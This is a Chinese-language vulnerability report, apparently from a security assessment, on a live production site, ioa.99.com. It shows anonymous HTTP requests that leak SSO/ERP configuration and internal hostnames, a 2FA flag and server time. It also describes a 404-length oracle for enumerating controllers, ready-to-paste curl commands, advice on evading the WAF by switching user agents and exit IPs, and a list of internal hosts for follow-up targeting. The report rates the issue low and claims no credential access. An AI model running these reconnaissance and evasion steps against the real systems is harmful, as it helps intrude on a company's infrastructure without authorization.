# ioa.99.com 匿名 SSO/ERP 后端配置泄露（ASP.NET WebAPI）

## 0. 前置条件
- 目标：`https://ioa.99.com`（同族姊妹前端，登录页由自研 UC-SDK 引导；CNAME `ga-bp1h50sxoooxu8am6uazc.aliyunga0019.com` → `47.57.238.151` / `47.57.69.86`，阿里云 GA）。
- 无需任何认证：无 Cookie、无 Authorization、无参数。
- 指纹：响应头 `X-Powered-By: ASP.NET`（多数 404/500 都带），路由形态 `/api/{controller}/{action}`；根路径返回 UC 登录页。

## 1. 主漏洞：GetServerConfig 匿名回吐服务端配置
```http
GET /api/baseset/GetServerConfig HTTP/1.1
Host: ioa.99.com
User-Agent: Mozilla/5.0
Accept: */*
```
实测响应：
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 328

{"sdpAppId":"b4fb92a0-af7f-49<平台脱敏占位>-b270-8f62afac1133","env":"product",
 "qrLoginHost":"uc-h5.sdp.cn.<内部域>",
 "erp_api_service":"https://erp-api-service.sdp.cn.<内部域>/v1.0",
 "secondarySSODomains":"https://uc-sso.sdp.cn.<内部域>",
 "uc_origins_uc":"https://uc-gateway.sdp.cn.<内部域>",
 "uc_origins_sso":"https://uc-sso.sdp.cn.<内部域>"}
```
（`<内部域>` 为厂商内部域名后缀，实测样本中形如 `ndhy.com`；不同站点/环境会变，以现场回显为准。）

泄露内容：
| 字段 | 意义 |
|---|---|
| `sdpAppId` | SDP（零信任/SASE）应用标识，可用于复刻 SSO 跳转链/钓鱼页参数 |
| `env=product` | 证实为生产环境 |
| `qrLoginHost` | 扫码登录 H5 域名 |
| `erp_api_service` | ERP API 服务基址（含版本前缀 `/v1.0`），后续定向验证入口 |
| `secondarySSODomains` / `uc_origins_sso` | 二级 SSO 域，令牌流程相关 |
| `uc_origins_uc` | UC 网关源站域名 |

## 2. 同控制器其余匿名 action
```http
GET /api/baseset/GetServerTime HTTP/1.1
Host: ioa.99.com
→ 200  "2026-11-12 02:11:32"      # 服务端时间，可用于时间戳/签名窗口推断
```

## 3. 匿名可读登录策略标志
```http
GET /api/PersonalProfileApi/GetIs2FALogin HTTP/1.1
Host: ioa.99.com
→ 200  "1"
```
带 `?account=` / `?userName=` 响应不变 —— 不是账号存在性 oracle，别当枚举点用。

## 4. 附带 oracle：WebAPI 默认 404 文案区分控制器/动作是否存在
```http
# 阴性：控制器不存在 → 195B
GET /api/ZZQNoSuchCtl/ZZQAction
→ 404 {"Message":"找不到与请求 URI ... 匹配的 HTTP 资源。",
        "MessageDetail":"未找到与名为“ZZQNoSuchCtl”的控制器匹配的类型。"}

# 阳性：控制器存在、动作不存在 → 237B
GET /api/PersonalProfileApi/ZZQNoSuchAction
→ 404 {"Message":"...",
        "MessageDetail":"在控制器“PersonalProfileApi”上找不到与名称“ZZQNoSuchAction”匹配的操作。"}
```
判据：**响应体是否点名该控制器**即可确认该 controller 部署存在；动作层同理。批量枚举时按响应长度分桶（195 / 237 / 其他）最快。

## 5. 复现步骤（可直接照抄）
```bash
B=https://ioa.99.com
curl -sk -D- "$B/api/baseset/GetServerConfig"                       # 主判据
curl -sk "$B/api/baseset/GetServerTime"                             # 辅助
curl -sk "$B/api/PersonalProfileApi/GetIs2FALogin"                  # 辅助
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$B/api/ZZQNoSuchCtl/ZZQAction"
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$B/api/PersonalProfileApi/ZZQNoSuchAction"
```

## 6. 失败排查
- 根路径不是 UC-SDK 登录页 → 不是同一产品，`/api/*` 大概率全 404。
- 前置 GA/WAF 对裸 curl 回 403 / 0 字节：补正常 UA、加大间隔、换出口 IP。
- 路径不认识：从登录页 JS（UC-SDK bundle）里 grep `GetServerConfig` / `baseset` 拿准确路径，WebAPI 不区分大小写但前缀可能带子应用目录。

## 7. 危害边界（实测结论）
- 已达成：匿名读取生产 SSO/ERP 引导配置、内部主机名拓扑、服务端时间、2FA 标志、控制器枚举。
- **未**取得：任何凭据、会话、业务数据；接口本身是登录页引导配置，疑似设计内公开 → 定级 low。
- 可延伸：`erp_api_service` / `uc-gateway` / `uc-sso` 主机名用于后续定向验证（另立条目，勿在本条目下宣称已取权）。同族 `erp.99.com` 被 WAF 整体拦截，本前端是其可达姊妹站。
